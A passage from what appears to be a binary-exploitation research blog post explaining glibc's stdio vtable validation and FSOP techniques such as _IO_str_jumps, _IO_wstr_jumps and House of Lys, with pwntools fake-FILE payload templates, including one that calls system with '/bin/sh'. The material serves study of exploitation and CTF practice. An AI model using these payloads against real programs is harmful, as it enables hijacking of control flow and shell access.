  if (__dlopen != NULL)
    return;
#endif

  __libc_fatal ("Fatal error: glibc detected an invalid stdio handle\n");
}
```

Later on, in version 2.27, it would end up getting its second check modified: 

```c
// only this part changed:
  {
    Dl_info di;
    struct link_map *l; //HERE ! _dl_open_hook check removed.
    if (!rtld_active ()
        || (_dl_addr (_IO_vtable_check, &di, &l, NULL) != 0
            && l->l_ns != LM_ID_BASE))
      return;
  }

```

#### First check


The first thing you can see is `IO_accept_foreign_vtables`, a global variable. Normally it's null, and so `flag` is normally null as well. If somehow (more on this later) `flag` ends up with the address of `_IO_vtable_check` instead, it returns early. Otherwise, it continues checking.

This next part is about dynamic linkers and what exceptions they cause.

#### Dynamic linkers

First a word about `dlopen()`. As you (hopefully) remember, a dynamic linker (ld.so) loads the functions from libc.so.6 into your process at startup, and connects your calls to it.

The linker keeps a list with all the loaded shared libraries (like libc), and it uses that to find specific symbols like `printf`. That list is called a *namespace*.

So a *namespace* is a list of loaded libraries with their own symbol lookups. All programs start with one namespace, which is namespace 0.

`dlopen` is used to load libraries into a program while it's running. That's used for plugins, for example. 

It goes into namespace 0 (assuming it was called from namespace 0), and it uses what it needs from there, like the already existing libc (if that's a shared dependency). Also, if it was already included in the namespace, it doesn't create another copy.

`dlmopen` will do the same thing except create a separate namespace for the library. That way, it's going to need to get a copy of every dependency as well. So whatever it needs, it also copies into this new namespace.

So basically, functions like `dlmopen()` (instead of `dlopen()` which can normally adds libraries to the same set) can load shared libraries into multiple linker namespaces. Like:

- namespace 0

  - libc.so

- namespace 1

  - libc.so

  - gaga.so


If namespace 0 passes a FILE structure to namespace 1, then its vtable still belongs in namespace 0.

So then, glibc says, if I'm not the default namespace, don't reject foreign vtables.

#### Second check

I'll start with the part that remains identical in all libc versions; the second half of the check.

```c
(_dl_addr (_IO_vtable_check, &di, &l, NULL) != 0
            && l->l_ns != LM_ID_BASE)
```

This function, `_dl_addr`, checks what loaded object `_IO_vtable_check` belongs to, and loads the the object's link map into `l`.

A linked map is a linked list structure which contains information about each loaded library, including its full path and base address.

So `l` ends up pointing to the current `libc.so`'s link map structure, and `l->l_ns` is essentially just `shared_object->namespace`; `LM_ID_BASE`, or namespace 0, is just the default namespace every process starts in.

That whole thing just checks if we're operating in the default namespace. If we're not, we can't be sure about the `vtable`'s location. 

We can pass the vtable from namespace 0 to another namespace, but not the other way around, to protect the main libc.

---

Now, going back to the first half of the check.

```c
_dl_open_hook != NULL
```

`_dl_open_hook` is a pointer to a a structure of functions: hooks, that behave just like `__malloc_hook` or `__free_hook`. It's what `__libc_dlopen_mode`, `__libc_dlsym`, `__libc_dlclose` call before doing anything else:

```c
void *
__libc_dlsym (void *map, const char *name)
{
  struct do_dlsym_args args;
  args.map = map;
  args.name = name;

#ifdef SHARED
  if (__glibc_unlikely (_dl_open_hook != NULL))
    return _dl_open_hook->dlsym (map, name);
...
```

This check happened because `_dl_open_hook` could be used as an indicator of multiple libcs. Here is how it gets set up:

```c
#ifndef SHARED
void
__libc_register_dl_open_hook (struct link_map *map)
{
  struct dl_open_hook **hook;

  hook = (struct dl_open_hook **) __libc_dlsym_private (map, "_dl_open_hook");
  if (hook != NULL)
    *hook = &_dl_open_hook;
}
#endif


```

You should mind the `#ifndef SHARED` above this whole thing; The only time the hook actually setup function even *exists* is if we're a non-shared (static) libc that is planning to load other dynamic libraries later.

The original, static libc is the one opening the next ones, right? And the `__dlopen` that a static libc has access to will forcefully call this function.

```c
void *
__dlopen (const char *file, int mode DL_CALLER_DECL)
{
# ifdef SHARED
  if (__glibc_unlikely (_dlfcn_hook != NULL))
    return _dlfcn_hook->dlopen (file, mode, DL_CALLER);
# endif

  struct dlopen_args args;
  args.file = file;
  args.mode = mode;
  args.caller = DL_CALLER;

# ifdef SHARED
  return _dlerror_run (dlopen_doit, &args) ? NULL : args.new;
# else // this is OUR case, a static libc trying to load another one
  if (_dlerror_run (dlopen_doit, &args))
    return NULL;

  __libc_register_dl_open_hook ((struct link_map *) args.new);
  __libc_register_dlfcn_hook ((struct link_map *) args.new);

  return args.new;
# endif
}

```

Because working with two loaders isn't a great idea, it sets up the newly opened libc's `_dl_open_hook` to have it return to the static libc's implementation instead.

That's why `__libc_register_dl_open_hook` gets called inside of both `__dlmopen` and `__dlopen` which we discussed earlier; but, only if `SHARED` is not defined.

So when a new library is loaded inside of a statically linked binary, it sets up its `_dl_open_hook` with a value. That's why the check exists and that's the assumption it used to make. Since it's not NULL, we're inside a libc opened later by the process, so we can exit the check early.

---

However, corrupting the hook would lead to the check easily getting bypassed. So starting from 2.27, it was modifed.

```c
!rtld_active ()
```

The C file began importing `<ldsodefs.h>`. Instead of trusting that nobody tampered with `_dl_open_hook`, it checks for `!rtld_active()`:

```c
#ifdef SHARED
static inline bool
rtld_active (void)
{
  /* The default-initialized variable does not have a non-zero
     dl_init_all_dirs member, so this allows us to recognize an
     initialized and active ld.so copy.  */
  return GLRO(dl_init_all_dirs) != NULL;
}
#endif

...

#  define GLRO(name) _rtld_global_ro._##name
```

(Mind the `#ifdef SHARED`! This only exists inside of a loaded library.)

It's checking some *read only* global varables from the loader.

If we're assuming that we're a static program that loaded a libc using `dlopen`, it means we loaded up its linker as well. Except this linker never ran a `dl_main` to set up this variable, meaning it'll be NULL; so, we can assume that this `ld.so` isn't the loader that the program is actually using. Meaning, we can assume that this libc was loaded past startup as well.

So `rtld_active` is going to be false in this case (because the *runtime loader is not active*).

Even though a statically linked libc will have a non-null `_dl_init_all_dirs`, `rtld_active` from the loaded library will never be able to reach it, since it can only check its own inactive loader.

```c
/* All search directories defined at startup.  This is assigned a
     non-NULL pointer by the ld.so startup code (after initialization
     to NULL), so this can also serve as an indicator whether a copy
     of ld.so is initialized and active.  See the rtld_active function
     below.  */
  EXTERN struct r_search_path_elem *_dl_init_all_dirs;
  
```


#### Third check


```c
  if (__dlopen != NULL)
    return;
#endif

```

And the last check is meant for statically linked binaries only.

If a binary is statically linked, it copies whatever symbol it needs from libc into the memory, it doesn't use any foreign calls.

But  `__dlopen` can still be called, to load libraries. That means that a FILE might be passed back and forth between the binary's static-libc and the newly opened library libc.so.

Our check `__dlopen != NULL` verifies whether the `__dlopen` code was loaded into the binary. If it was, it means that sometime, somewhere, the static binary calls the `__dlopen` function.

And something interesting is that some parts of glibc use `__dlopen` for loading interal modules at runtime, and even if the binary never specifies the function, it gets loaded anyways! 

By internal modules I mean something like how `fopen` will pull in `fileops.c`. Because `fileops.c` supports the `ccs=` mode of fopen (choosing a character encoding for wide I/O), it also pulls in the `gconv` conversion code, even if the program never uses `ccs=`.

Since only a few encodings are built into libc, `gconv` loadds the rest of them from separate `.so` files at runtime with `__libc_dlopen_mode`.

So checks are just abandoned for this case... static binaries are just left to fend out for themselves :(

---

### Attack vectors

If you remember, at [_wide_data](/writeup-blog/research/fsop/#_wide_data), the `_IO_WIDE_JUMPS_FUNC` macro leading to the vtable function just... didn't call `IO_validate_vtable` for some reason.

```c
#define WJUMP0(FUNC, THIS) (_IO_WIDE_JUMPS_FUNC(THIS)->FUNC) (THIS)
#define _IO_WIDE_JUMPS_FUNC(THIS) _IO_WIDE_JUMPS(THIS)
...

#define _IO_JUMPS_FUNC(THIS) (IO_validate_vtable (_IO_JUMPS_FILE_plus (THIS)))

```

I checked and it *still* doesn't call it in 2.44. But the point is, using this vtable or similar ones will bypass the `IO_validate_vtable`. And let's see how that can be useful to us.

There *are* ways to get around the other three checks above as well, but these are less common, as they normally require (at least) an additional arbitrary write. The first one requires overwriting the pointer guard, the second one through `_dl_open_hook` if the version permits it. 

That's why most exploits focus on just using a preexisting vtable instead of messing with the dynamic libraries.

The next vulnerabilities are going to be categorized by the latest version in which they are still exploitable. And I'm going to mention whatever patches came out in each version as well.

All of them require a write primitive, targeting either `_IO_list_all` or a file stream directly; either through House of Orange, largebin attacks, or whatever else you can achieve. 

Also, a lot of the times, I use `heap + 0x10` for the `_lock` field in my payloads; this is because it needs to hold a pointer to a null value. But obviously, any other such address will work, there are plenty in libc; so a heap leak isn't required for that.

## 2.27

### malloc_printerr patch

What's notable in this version is that `malloc_printerr` stopped calling `abort`.

Triggering `fflush(stderr)` could previously be achieved through:

- `malloc_printerr`
  - `abort`
    - `fflush` = `_IO_flush_all_lockp` 

However, `malloc_printerr` was simplified in 2.27:

```c
static void
malloc_printerr (const char *str)
{
  __libc_message (do_abort, "%s\n", str);
  __builtin_unreachable ();
}
```


## 2.28

### _IO_str_jumps 

This vtable is normally used for string streams. A string stream is a memory buffer that is treated like an _IO_FILE object. 

The entire `vfprintf` and `vfscanf` functions are written with FILEs in mind. So then, how does `sprintf` work, since it's working with a user-specified memory buffer? It wraps your buffer in a fake FILE. Yep.

![screenshot](file.png#center)

That means that with this string stream you can use functions meant solely for _IO_FILE objects, but on a memory buffer. 

This is how the structure looks like in modern glibc:

```c
typedef struct _IO_strfile_
{
  struct _IO_streambuf _sbf;
  struct _IO_str_fields _s;
} _IO_strfile;

struct _IO_streambuf
{
  FILE _f;
  const struct _IO_jump_t *vtable;
};

struct _IO_str_fields
{
  /* These members are preserved for ABI compatibility.  The glibc
     implementation always calls malloc/free for user buffers if
     _IO_USER_BUF or _IO_FLAGS2_USER_WBUF are not set.  */
  _IO_alloc_type _allocate_buffer_unused;
  _IO_free_type _free_buffer_unused;
};

```

It's basically just an `_IO_FILE_plus` structure with an `_IO_str_fields` field appended to it. However, you might notice that both the elements of `_IO_str_fields` are *unused*. Well, it wasn't always the case. Let's look at the 2.24 version of the struct:

```c
typedef void *(*_IO_alloc_type) (_IO_size_t);
typedef void (*_IO_free_type) (void*);

struct _IO_str_fields
{
  _IO_alloc_type _allocate_buffer;
  _IO_free_type _free_buffer;
};

```

So clearly *something* happened that got them to become unused.

#### _IO_str_overflow

The function where the exploit actually happens is `_IO_str_overflow`. This is called through:


- `malloc_printerr`
  - `abort`
    - `fflush` = `_IO_flush_all_lockp` (rip in 2.27)
          

- `__malloc_assert`
  - `fflush (stderr)` (rip in 2.36)

- `exit`



If you remember, an overflow function is meant handle the buffer being full, by flushing the output to disk.

But we're talking about a memory buffer here, so this function is meant to extend the memory buffer so the write can continue (if permitted).

In normal FILEs, after flushing output to disk, the area inside the `_IO_buf` buffer is safe to overwrite. But in string streams, it would just... overwrite the buffer itself. That's why it tries extending the buffer.

Here is the function:

```c
#define _IO_blen(fp) ((fp)->_IO_buf_end - (fp)->_IO_buf_base)

int
_IO_str_overflow (_IO_FILE *fp, int c)
{
  int flush_only = c == EOF;
  _IO_size_t pos;
  if (fp->_flags & _IO_NO_WRITES)
      return flush_only ? 0 : EOF;
  if ((fp->_flags & _IO_TIED_PUT_GET) && !(fp->_flags & _IO_CURRENTLY_PUTTING))
    {
      fp->_flags |= _IO_CURRENTLY_PUTTING;
      fp->_IO_write_ptr = fp->_IO_read_ptr;
      fp->_IO_read_ptr = fp->_IO_read_end;
    }
  // current position inside buffer
  pos = fp->_IO_write_ptr - fp->_IO_write_base;
  // did we go past the _IO_buf space?
  if (pos >= (_IO_size_t) (_IO_blen (fp) + flush_only))
    {
      if (fp->_flags & _IO_USER_BUF) /* not allowed to enlarge */
	return EOF;
      else
	{
      // we ARE allowed to enlarge
	  char *new_buf;
	  char *old_buf = fp->_IO_buf_base;
	  size_t old_blen = _IO_blen (fp);
	  _IO_size_t new_size = 2 * old_blen + 100;
	  
	  // extend the _IO_buf buffer space.
	  // weird if new size is smaller than previous size isn't it? lol
	  if (new_size < old_blen)
	    return EOF;
	  new_buf
	    = (char *) (*((_IO_strfile *) fp)->_s._allocate_buffer) (new_size);	    
      ...

```

It's actually a bit longer than this but it's not quite relevant to the exploit anymore.

All it does is it copies the data from the old `_IO_buf` into the new `_IO_buf`, and after that it frees the old `_IO_buf` buffer. 

Also it calls `_IO_setb` to set everything up again, and updates all the fp's `_IO_write`/`_IO_read` pointers.

All we care about is this line:

```c
(char *) (*((_IO_strfile *) fp)->_s._allocate_buffer) (new_size);

```

If we control the `_IO_FILE` object, we can modify its vtable to `_IO_str_jumps` and on overflow it's going to jump to this function.

Since we control the structure, we control the `_s` structure inside of it as well; What this does is call the `_allocate_buffer` function of `_s` with `new_size` as a parameter.

The offset from the fake file to `_allocate_buffer` is `0xe0`.

Before it reaches that code path though, it needs to satisfy some checks:

- `fp->_flags & _IO_NO_WRITES` needs to be false

- `fp->_flags & _IO_USER_BUF` needs to be false

- `pos >= (_IO_size_t) (_IO_blen (fp) + flush_only)`

  - `(_IO_write_ptr - _IO_write_base) >= (_IO_buf_end - IO_buf_base) - 1`
  
And the argument the function is called will be `new_size = 2 * old_blen + 100`.

#### Template

Here is how a fake file structure should look like:

(You can also use pwntools' `FileStructure` but whatever, I prefer doing it this way.)

```python
class File:
	flags = 0x0
	_IO_read_ptr = 8
	_IO_read_end = 16
	_IO_read_base = 24
	_IO_write_base = 32
	_IO_write_ptr = 40
	_IO_write_end = 48
	_IO_buf_base = 56
	_IO_buf_end = 64
	_chain = 104
	_fileno = 112
	_lock = 136
	_offset = 144
	_mode = 192
	vtable = 0xd8
	_allocate_buffer = 0xe0 
	
fake_file = flat({
    File.flags: 0x0,
    8: fake_size,
    0x10: fd,
    0x18: bk,
	File._IO_write_base: 0,
	File._IO_write_ptr: (rdi - 100) // 2 + 1,
	File._IO_buf_base: 0,
	File._IO_buf_end: (rdi - 100) // 2,
	File._lock: heap, # always needs to point to *address = NULL
	File._mode: 0xffffffff,
	File.vtable: libc.sym._IO_str_jumps,
	File._allocate_buffer: 0xdeadbeef,
}, filler = b'\x00', word_size=64)
```

This works for an even rdi, might need adjusting otherwise.

The `_IO_str_overflow` codepath is also leveraged in other different exploits, such as the original version of [House of Corrosion](https://github.com/CptGibbon/House-of-Corrosion). The only difference is what leads to `stderr`'s (or other file streams') corruption.

#### _IO_str_finish


There is also the `_IO_str_finish` code path:

```c
void
_IO_str_finish (_IO_FILE *fp, int dummy)
{
  if (fp->_IO_buf_base && !(fp->_flags & _IO_USER_BUF))
    (((_IO_strfile *) fp)->_s._free_buffer) (fp->_IO_buf_base);
  fp->_IO_buf_base = NULL;

  _IO_default_finish (fp, 0);
}
```

It's pretty much the same thing, except this time `_IO_buf_base` is taken as an argument directly and there's less checks.

You can get this called by shifting the vtable so the finish slot falls on top of the overflow slot (since it's right before it, `-8` works).

Then, you only need to satisfy `!(fp->_flags & _IO_USER_BUF)` and `fp->_IO_buf_base`. And apparently also `_IO_write_ptr > _IO_write_base`.

If you noticed, this time `_free_buffer` is getting called, at offset `0xe8`.

#### Template


```python
class File:
	flags = 0x0
	_IO_read_ptr = 8
	_IO_read_end = 16
	_IO_read_base = 24
	_IO_write_base = 32
	_IO_write_ptr = 40
	_IO_write_end = 48
	_IO_buf_base = 56
	_IO_buf_end = 64
	_chain = 104
	_fileno = 112
	_lock = 136
	_offset = 144
	_mode = 192
	vtable = 0xd8
	_free_buffer = 0xe8 
	
fake_file = flat({
    File.flags: 0x0,
    8: fake_size,
    0x10: fd,
    0x18: bk,
	File._IO_write_base: 0,
	File._IO_write_ptr: 1,
	File._IO_buf_base: rdi,
	File._lock: heap, # always needs to point to *address = NULL
	File._mode: 0xffffffff,
	File.vtable: libc.sym._IO_str_jumps - 8,
	File._free_buffer: 0xdeadbabe,
}, filler = b'\x00', word_size=64)
```

Either that or getting `fclose` called (unlikely to happen).

### _IO_wstr_jumps

#### _IO_wstr_overflow

This is part of the `_IO_wstr_jumps` and `_IO_wstrn_jumps` vtables. Pretty much the exact same thing happens as in the `_IO_str_jumps` version, except verifications are done on the [`_wide_data`](/writeup-blog/research/fsop/#_wide_data) buffer.

```c
_IO_wstr_overflow (_IO_FILE *fp, _IO_wint_t c)
{
  int flush_only = c == WEOF;
  _IO_size_t pos;
  if (fp->_flags & _IO_NO_WRITES)
      return flush_only ? 0 : WEOF;
  if ((fp->_flags & _IO_TIED_PUT_GET) && !(fp->_flags & _IO_CURRENTLY_PUTTING))
    {
      fp->_flags |= _IO_CURRENTLY_PUTTING;
      fp->_wide_data->_IO_write_ptr = fp->_wide_data->_IO_read_ptr;
      fp->_wide_data->_IO_read_ptr = fp->_wide_data->_IO_read_end;
    }
  pos = fp->_wide_data->_IO_write_ptr - fp->_wide_data->_IO_write_base;
  if (pos >= (_IO_size_t) (_IO_wblen (fp) + flush_only))
    {
      if (fp->_flags2 & _IO_FLAGS2_USER_WBUF) /* not allowed to enlarge */
	return WEOF;
      else
	{
	  wchar_t *new_buf;
	  wchar_t *old_buf = fp->_wide_data->_IO_buf_base;
	  size_t old_wblen = _IO_wblen (fp);
	  _IO_size_t new_size = 2 * old_wblen + 100;

	  if (__glibc_unlikely (new_size < old_wblen)
	      || __glibc_unlikely (new_size > SIZE_MAX / sizeof (wchar_t)))
	    return EOF;

	  new_buf
	    = (wchar_t *) (*((_IO_strfile *) fp)->_s._allocate_buffer) (new_size
									* sizeof (wchar_t));
									
...
```

`new_size * sizeof (wchar_t)` is going to change our maths for the first argument, since `wchar_t` is 4 bytes long. 

And since we're substracting `*wchar_t`s, the difference is divided by 4 (the size of the data). Instead of `_wide_data->_IO_write_ptr - _wide_data->_IO_write_base`, `pos` is going to be computed to `(_wide_data->_IO_write_ptr - _wide_data->_IO_write_base) / 4`.

And so is the other one.

`rdi` = `new_size * sizeof (wchar_t))` 

`rdi` = `[2 * (wbuf_end - wbuf_start )// 4) + 100] * 4`

`rdi` = `[2 * (wbuf_end) // 4) + 100] * 4`

`rdi // 4 - 100` = `wbuf_end // 2`

`rdi // 2 - 200` = `wbuf_end`

This means our `rdi` can only be a multiple of 4, though.

Conditions:

- `!(fp->_flags & _IO_NO_WRITES)`

- `!(fp->_flags & _IO_TIED_PUT_GET)`

- `pos >= _IO_wblen - 1`

- `!(fp->_flags2 & _IO_FLAGS2_USER_WBUF)`

#### Template

```python
class File:
	flags = 0x0
	_IO_read_ptr = 8
	_IO_read_end = 16
	_IO_read_base = 24
	_IO_write_base = 32
	_IO_write_ptr = 40
	_IO_write_end = 48
	_IO_buf_base = 56
	_IO_buf_end = 64
	_chain = 104
	_fileno = 112
	_lock = 136
	_offset = 144
	_wide_data = 160
	_mode = 192
	vtable = 0xd8
	_allocate_buffer = 0xe0 
	
class _IO_wide_data:
    _IO_read_ptr = 0
    _IO_read_end = 8
    _IO_read_base = 16
    _IO_write_base = 24
    _IO_write_ptr = 32
    _IO_write_end = 40
    _IO_buf_base = 48
    _IO_buf_end = 56
    _IO_codecvt = 104
    _wide_vtable = 224
	
fake_file = flat({
    File.flags: 0x0,
    8: fake_size,
    0x10: fd,
    0x18: bk,
	File._lock: heap, # always needs to point to *address = NULL
	File._wide_data: fake_file_addr + 0xe8,
	File._mode: 0xffffffff,
	File.vtable: libc.sym._IO_wstr_jumps, 
	File._allocate_buffer: 0xdeadbeef,
	# start of _wide_data
	0xe8:
	{
      _IO_wide_data._IO_write_base:0,
      _IO_wide_data._IO_write_ptr: (rdi // 2 - 200) + 4,
      _IO_wide_data._IO_buf_base: 0,
      _IO_wide_data._IO_buf_end: (rdi // 2 - 200),	
	}
}, filler = b'\x00', word_size=64)
```

Good luck finding the `_IO_wstr_jumps` symbol, though. I usually look for a more well-known function inside the `vtable` and then search all pointers to it.

#### _IO_wstr_finish

This is known for being used in the HITCON 2017 Ghost in The Heap chall.

Also part of the `_IO_wstr_jumps` and `_IO_wstrn_jumps` vtables:


```c
void
_IO_wstr_finish (_IO_FILE *fp, int dummy)
{
  if (fp->_wide_data->_IO_buf_base && !(fp->_flags2 & _IO_FLAGS2_USER_WBUF))
    (((_IO_strfile *) fp)->_s._free_buffer) (fp->_wide_data->_IO_buf_base);
  fp->_wide_data->_IO_buf_base = NULL;

  _IO_wdefault_finish (fp, 0);
}
```

We can just shift the table by 8 again; and it's going to be a much simpler payload as well.

But we need to satisfy `fp->_IO_write_ptr > fp->_IO_write_base` once again.

#### Template

```python
class File:
	flags = 0x0
	_IO_read_ptr = 8
	_IO_read_end = 16
	_IO_read_base = 24
	_IO_write_base = 32
	_IO_write_ptr = 40
	_IO_write_end = 48
	_IO_buf_base = 56
	_IO_buf_end = 64
	_chain = 104
	_fileno = 112
	_lock = 136
	_offset = 144
	_wide_data = 160
	_mode = 192
	vtable = 0xd8
	_allocate_buffer = 0xe0 
	_free_buffer = 0xe8 
	
class _IO_wide_data:
    _IO_read_ptr = 0
    _IO_read_end = 8
    _IO_read_base = 16
    _IO_write_base = 24
    _IO_write_ptr = 32
    _IO_write_end = 40
    _IO_buf_base = 48
    _IO_buf_end = 56
    _IO_codecvt = 104
    _wide_vtable = 224
	
fake_file = flat({
    File.flags: 0x0,
    8: fake_size,
    0x10: fd,
    0x18: bk,
    File._IO_write_ptr: 1,
    File._IO_write_base: 0,
	File._lock: heap, # always needs to point to *address = NULL
	File._wide_data: fake_file_addr + 0x100,
	File._mode: 0xffffffff,
	File.vtable: libc.sym._IO_wstr_jumps - 8, 
	File._free_buffer: 0xdeadbeef,
	# start of _wide_data
	0x100:
	{
      _IO_wide_data._IO_buf_base: rdi,
	}
}, filler = b'\x00', word_size=64)
```

---

All of these were patched in 2.28 though. The functions `_allocate_buffer` and `_free_buffer` were replaced with actual `malloc` and `free` calls.

## 2.35

### House of Crust

There was a bug present in some libc version between 2.27 and 2.35 where the vtables of functions would just... end up mapped as writeable. Yeah, you heard that right! ALL of these checks, and yet you could overwrite any slot inside of `_IO_file_jumps` you'd like.

The only place I heard about this was on the [github page for House of Crust](https://github.com/c4ebt/House-of-Rust).  

For this, you'd of course need a write-what-where primitive. But this is as good as a `__free_hook` write, if not better. 

But how the hell could this end up happening? The stdio vtables are supposed to be RelRO. Technically, the loader is supposed to do some relocations (because of ASLR), and after it's finished modifying them, `mprotect` the `PT_GNU_RELRO` segment to ensure they're read only.

But the `PT_GNU_RELRO` segment didn't actually cover the page the vtables landed on in some distro builds. This exact bug is called glibc bug 25812. 

So keep an eye out for this, it's more common than you'd think!

## 2.36

### __malloc_assert patch

In 2.36, `__malloc_assert` stopped calling `__fxprintf` and `abort`:

```c
_Noreturn static void
__malloc_assert (const char *assertion, const char *file, unsigned int line,
		 const char *function)
{
  __libc_message (do_abort, "\
Fatal glibc error: malloc assertion failure in %s: %s\n",
		  function, assertion);
  __builtin_unreachable ();
}
```

This renders a few codepaths obsolete; for example, House of Kiwi. 

In 2.37, this function was removed altogether.



### _IO_obstack_jumps

The obstack is a weird thing. Obstack stands for object stack. It's similar to `malloc` in a way, except it's less complicated and works more like a stack (but it still lives on the heap).

What it's good at is making allocations much much cheaper. And, you don't need to know the final size of the object, you can keep pushing data until you call `obstack_finish`:

```c
obstack_grow(&ob, "I am", 4); // start object
obstack_1grow(&ob, ' '); // for just 1 byte
obstack_grow(&ob, "Obstack", 7);
obstack_1grow(&ob, '\0');

char* s = obstack_finish(&ob);

```

After finishing, you get an intact pointer. Until then, not really.

When freeing, the obstack will also free eveything that comes in the obstack memory after the freed object. 

If the obstack looks like:

```c
&ob:
  s3 = "I remain intact"
  s2 = "I am Obstack"
  a = 5;
  b = 6;
  s1 = "Don't delete me plz"
```

Then freeing `s2` with `obstack_free(&ob, s2)` will free `a`, `b` and `s1` as well. But since `s3` comes before it in memory, it's going to survive.

This is useful for a compiler, for example. When parsing a function, it will allocate a bunch of things on the obstack, and when the function is over, it can just pop everything cheaply.

Underneath this, it's a big malloc chunk, and you get little pieces of it via a `next_free` pointer.

But why is this relevant to FSOP? It's all because of the function `obstack_printf`, which formats text right onto the obstack. 

But `vfprintf` was intended to output to a FILE object, as you should know already. So glibc decided to wrap obstack inside a FILE struct:

```c
struct _IO_obstack_file
{
  struct _IO_FILE_plus file;
  struct obstack *obstack;
};

struct obstack          /* control current object in current chunk */
{
  long chunk_size;              /* preferred size to allocate chunks in */
  struct _obstack_chunk *chunk; /* address of current struct obstack_chunk */
  char *object_base;            /* address of object we are building */
  char *next_free;              /* where to add next char to current object */
  char *chunk_limit;            /* address of char after current chunk */
  union
  {
    PTR_INT_TYPE tempint;
    void *tempptr;
  } temp;                       /* Temporary for some macros.  */
  int alignment_mask;           /* Mask of alignment for each object. */
  /* These prototypes vary based on 'use_extra_arg', and we use
     casts to the prototypeless function type in all assignments,
     but having prototypes here quiets -Wstrict-prototypes.  */
  struct _obstack_chunk *(*chunkfun) (void *, long);
  void (*freefun) (void *, struct _obstack_chunk *);
  void *extra_arg;              /* first arg for chunk alloc/dealloc funcs */
  unsigned use_extra_arg : 1;     /* chunk alloc/dealloc funcs take extra arg */
  unsigned maybe_empty_object : 1; /* There is a possibility that the current
				      chunk contains a zero-length object.  This
				      prevents freeing the chunk if we allocate
				      a bigger chunk to replace it. */
  unsigned alloc_failed : 1;      /* No longer used, as we now call the failed
				     handler on error, but retained for binary
				     compatibility.  */
};

```

And it even got its own vtable, `_IO_obstack_jumps`. It got two special functions:

- The `_IO_obstack_overflow` function, which extends the obstack buffer when more room is needed, similarly to the previous `_IO_str_overflow` function;

- The `_IO_obstack_xsputn` function.

---

### House of Lys

#### _IO_obstack_overflow

```c
static int
_IO_obstack_overflow (FILE *fp, int c)
{
  struct obstack *obstack = ((struct _IO_obstack_file *) fp)->obstack;
  int size;

  /* Make room for another character.  This might as well allocate a
     new chunk a memory and moves the old contents over.  */
  assert (c != EOF);
  obstack_1grow (obstack, c);

  /* Setup the buffer pointers again.  */
  fp->_IO_write_base = obstack_base (obstack);
  fp->_IO_write_ptr = obstack_next_free (obstack);
  size = obstack_room (obstack);
  fp->_IO_write_end = fp->_IO_write_ptr + size;
  /* Now allocate the rest of the current chunk.  */
  obstack_blank_fast (obstack, size);

  return c;
}


```

```c

# define obstack_1grow(OBSTACK, datum)					      \
  __extension__								      \
    ({ struct obstack *__o = (OBSTACK);					      \
       if (__o->next_free + 1 > __o->chunk_limit)			      \
	 _obstack_newchunk (__o, 1);					      \
       obstack_1grow_fast (__o, datum);					      \
       (void) 0; })
       
```

You can think of `obstack_base` = `_IO_buf_base`, `next_free` = `_IO_write_ptr` and `_chunk_limit` = `_IO_buf_end`, kind of. If the `next_free` extends past the malloc chunk we've been using, it will create a new chunk with `_obstack_newchunk` to work with.

Otherwise it will just `*(__o->nextfree)++ = datum`.

```c
void
_obstack_newchunk (struct obstack *h, int length)
{
  struct _obstack_chunk *old_chunk = h->chunk;
  struct _obstack_chunk *new_chunk;
  long new_size;
  long obj_size = h->next_free - h->object_base;
  long i;
  long already;
  char *object_base;

  /* Compute size for new chunk.  */
  new_size = (obj_size + length) + (obj_size >> 3) + h->alignment_mask + 100;
  if (new_size < h->chunk_size)
    new_size = h->chunk_size;

  /* Allocate and initialize the new chunk.  */
  new_chunk = CALL_CHUNKFUN (h, new_size);
  if (!new_chunk)
    (*obstack_alloc_failed_handler)();
  h->chunk = new_chunk;
...
}
```

This is the similar part to `_IO_str_overflow` in my opinion. It will create a new chunk, with an extended calculated size, except instead of `_allocate_buffer` it will use `CALL_CHUNKFUN`.

```c
# define CALL_CHUNKFUN(h, size) \
  (((h)->use_extra_arg)							      \
   ? (*(h)->chunkfun)((h)->extra_arg, (size))				      \
   : (*(struct _obstack_chunk *(*)(long))(h)->chunkfun)((size)))
   
```

If you recall, `chunkfun`, `use_extra_arg` and `extra_arg` were all fields in the obstack struct. So if we have a fake file struct, we have a fake obstack. 

What you should keep in mind is the `assert (c != EOF);` (which is -1) condition, which can't always be met. That's why the next codepath I'll present is usually preferred.

#### Template

Now the layout:

```python
class File:
	flags = 0x0
	_IO_read_ptr = 8
	_IO_read_end = 16
	_IO_read_base = 24
	_IO_write_base = 32
	_IO_write_ptr = 40
	_IO_write_end = 48
	_IO_buf_base = 56
	_IO_buf_end = 64
	_chain = 104
	_fileno = 112
	_lock = 136
	_offset = 144
	_mode = 192
	vtable = 0xd8
	obstack = 0xe0 
	
class obstack:
    chunkfun       = 56
    extra_arg      = 56+16
    use_extra_arg  = 56+16+8
	
fake_file = flat({
	File._lock: heap, # always needs to point to *address = NULL
	File.vtable: libc.sym._IO_obstack_jumps, #adjust offset for _IO_obstack_overflow
	File.obstack: fake_file_addr + 0xe8 - obstack.chunkfun, #obviously can make payload smaller by setting this to a lower number
	0xe8: libc.sym.system, #chunkfun lands here
	0xe8 + (obstack.extra_arg - obstack.chunkfun): next(libc.search(b'/bin/sh\x00')),
	0xe8 + (obstack.use_extra_arg - obstack.chunkfun): 1,
}, filler = b'\x00', word_size=64)

```

### House of Obstack

House of Obstack traditionally uses the `_IO_obstack_xsputn` path; however, I've seen `_IO_obstack_overflow` being considered part of House of Obstack rather than Lys in some cases. Neither is right or wrong, it's just how some of the different Chinese posts I saw chose to name them.

#### _IO_obstack_xsputn

Let's take a look at this other obstack function as well:

```c
static size_t
_IO_obstack_xsputn (FILE *fp, const void *data, size_t n)
{
  struct obstack *obstack = ((struct _IO_obstack_file *) fp)->obstack;

  if (fp->_IO_write_ptr + n > fp->_IO_write_end)
    {
      int size;

      /* We need some more memory.  First shrink the buffer to the
	 space we really currently need.  */
      obstack_blank_fast (obstack, fp->_IO_write_ptr - fp->_IO_write_end);

      /* Now grow for N bytes, and put the data there.  */
      obstack_grow (obstack, data, n);

      /* Setup the buffer pointers again.  */
      fp->_IO_write_base = obstack_base (obstack);
      fp->_IO_write_ptr = obstack_next_free (obstack);
      size = obstack_room (obstack);
      fp->_IO_write_end = fp->_IO_write_ptr + size;
      /* Now allocate the rest of the current chunk.  */
      obstack_blank_fast (obstack, size);
    }
  else
    fp->_IO_write_ptr = __mempcpy (fp->_IO_write_ptr, data, n);

  return n;
}

#define obstack_blank_fast(h, n) ((h)->next_free += (n))

# define obstack_grow(OBSTACK, where, length)				      \
  __extension__								      \
    ({ struct obstack *__o = (OBSTACK);					      \
       int __len = (length);						      \
       if (__o->next_free + __len > __o->chunk_limit)\ //if current chunk is FULL
